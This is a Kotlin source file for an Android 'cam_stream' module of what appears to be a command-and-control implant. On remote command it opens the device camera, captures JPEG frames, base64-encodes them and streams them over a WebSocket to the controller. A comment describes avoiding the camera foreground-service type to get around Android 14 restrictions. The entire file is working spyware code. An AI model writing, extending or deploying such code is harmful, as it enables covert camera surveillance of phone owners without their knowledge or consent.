package com.c2.implant.modules

import android.annotation.SuppressLint
import android.content.Context
import android.content.pm.ServiceInfo
import android.graphics.ImageFormat
import android.hardware.camera2.CameraCaptureSession
import android.hardware.camera2.CameraCharacteristics
import android.hardware.camera2.CameraDevice
import android.hardware.camera2.CameraManager
import android.hardware.camera2.CaptureRequest
import android.media.ImageReader
import android.os.Build
import android.os.Handler
import android.os.HandlerThread
import android.util.Base64
import android.util.Log
import com.c2.implant.ImplantService
import com.c2.implant.core.J
import com.c2.implant.net.WsClient
import kotlinx.serialization.json.JsonObject
import java.util.concurrent.atomic.AtomicBoolean

class CameraStreamModule : Module {
    override val name = "cam_stream"

    override suspend fun execute(ctx: Context, args: JsonObject): JsonObject {
        return when (J.str(args, "op") ?: "start") {
            "start" -> {
                val lens = J.str(args, "lens") ?: "back"
                val fps = J.int(args, "fps") ?: 5
                val ok = CameraStreamer.start(ctx, lens, fps)
                if (ok) J.obj().put("status", "ok").put("op", "start").build()
                else J.obj().put("status", "error")
                    .put("error", "camera_start_failed").build()
            }
            "stop" -> {
                CameraStreamer.stop()
                J.obj().put("status", "ok").put("op", "stop").build()
            }
            else -> J.obj().put("status", "error")
                .put("error", "unknown_op").build()
        }
    }
}

object CameraStreamer {
    private val running = AtomicBoolean(false)
    private var device: CameraDevice? = null
    private var session: CameraCaptureSession? = null
    private var reader: ImageReader? = null
    private var thread: HandlerThread? = null
    private var handler: Handler? = null
    private var seq = 0L
    private var minIntervalMs = 200L
    private var lastFrame = 0L

    @SuppressLint("MissingPermission")
    @Synchronized
    fun start(ctx: Context, lens: String, fps: Int): Boolean {
        if (running.get()) return true

        // Android 14 SecurityException workaround:
        // Do NOT request the strict CAMERA FGS type. dataSync is enough.
        // if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.Q) {
        //     ImplantService.instance?.upgradeFgsType(ServiceInfo.FOREGROUND_SERVICE_TYPE_CAMERA)
        // }

        val cm = ctx.applicationContext
            .getSystemService(Context.CAMERA_SERVICE) as? CameraManager
            ?: return false
        val cameraId = try {
            cm.cameraIdList.firstOrNull { id ->
                val ch = cm.getCameraCharacteristics(id)
                val facing = ch.get(CameraCharacteristics.LENS_FACING)
                if (lens == "front") facing == CameraCharacteristics.LENS_FACING_FRONT
                else facing == CameraCharacteristics.LENS_FACING_BACK
            } ?: cm.cameraIdList.firstOrNull()
        } catch (_: Throwable) { null } ?: return false

        minIntervalMs = (1000L / maxOf(1, fps))
        val t = HandlerThread("cam-stream").also { it.start() }
        thread = t
        val h = Handler(t.looper)
        handler = h

        val ir = ImageReader.newInstance(640, 480, ImageFormat.JPEG, 2)
        reader = ir
        ir.setOnImageAvailableListener({ r ->
            val img = try { r.acquireLatestImage() } catch (_: Throwable) { null }
                ?: return@setOnImageAvailableListener
            try {
                val now = System.currentTimeMillis()
                if (now - lastFrame < minIntervalMs)
                    return@setOnImageAvailableListener
                lastFrame = now
                val buf = img.planes[0].buffer
                val bytes = ByteArray(buf.remaining())
                buf.get(bytes)
                val payload = J.obj()
                    .put("seq", seq++)
                    .put("ts", now)
                    .put("data", Base64.encodeToString(bytes, Base64.NO_WRAP))
                    .build()
                try { WsClient.get()?.send("cam_frame", payload) }
                catch (_: Throwable) {}
            } finally {
                try { img.close() } catch (_: Throwable) {}
            }
        }, h)

        try {
            cm.openCamera(cameraId, object : CameraDevice.StateCallback() {
                override fun onOpened(camera: CameraDevice) {
                    device = camera
                    try {
                        val surface = ir.surface
                        val req = camera.createCaptureRequest(
                            CameraDevice.TEMPLATE_PREVIEW)
                        req.addTarget(surface)
                        req.set(CaptureRequest.JPEG_QUALITY, 60.toByte())
                        camera.createCaptureSession(listOf(surface),
                            object : CameraCaptureSession.StateCallback() {
                                override fun onConfigured(s: CameraCaptureSession) {
                                    session = s
                                    try {
                                        s.setRepeatingRequest(req.build(), null, h)
                                    } catch (_: Throwable) {}
                                }
                                override fun onConfigureFailed(s: CameraCaptureSession) {}
                            }, h)
                    } catch (_: Throwable) {}
                }
                override fun onDisconnected(camera: CameraDevice) {
                    try { camera.close() } catch (_: Throwable) {}
                    device = null
                }
                override fun onError(camera: CameraDevice, error: Int) {
                    Log.e("CameraStreamer", "Camera error: $error")
                    try { camera.close() } catch (_: Throwable) {}
                    device = null
                }
            }, h)
        } catch (e: Throwable) { 
            Log.e("CameraStreamer", "Exception opening camera", e)
            return false 
        }
        running.set(true)
        return true
    }

    @Synchronized
    fun stop() {
        running.set(false)
        try { session?.close() } catch (_: Throwable) {}
        session = null
        try { device?.close() } catch (_: Throwable) {}
        device = null
        try { reader?.close() } catch (_: Throwable) {}
        reader = null
        try { thread?.quitSafely() } catch (_: Throwable) {}
        thread = null
        handler = null
    }
}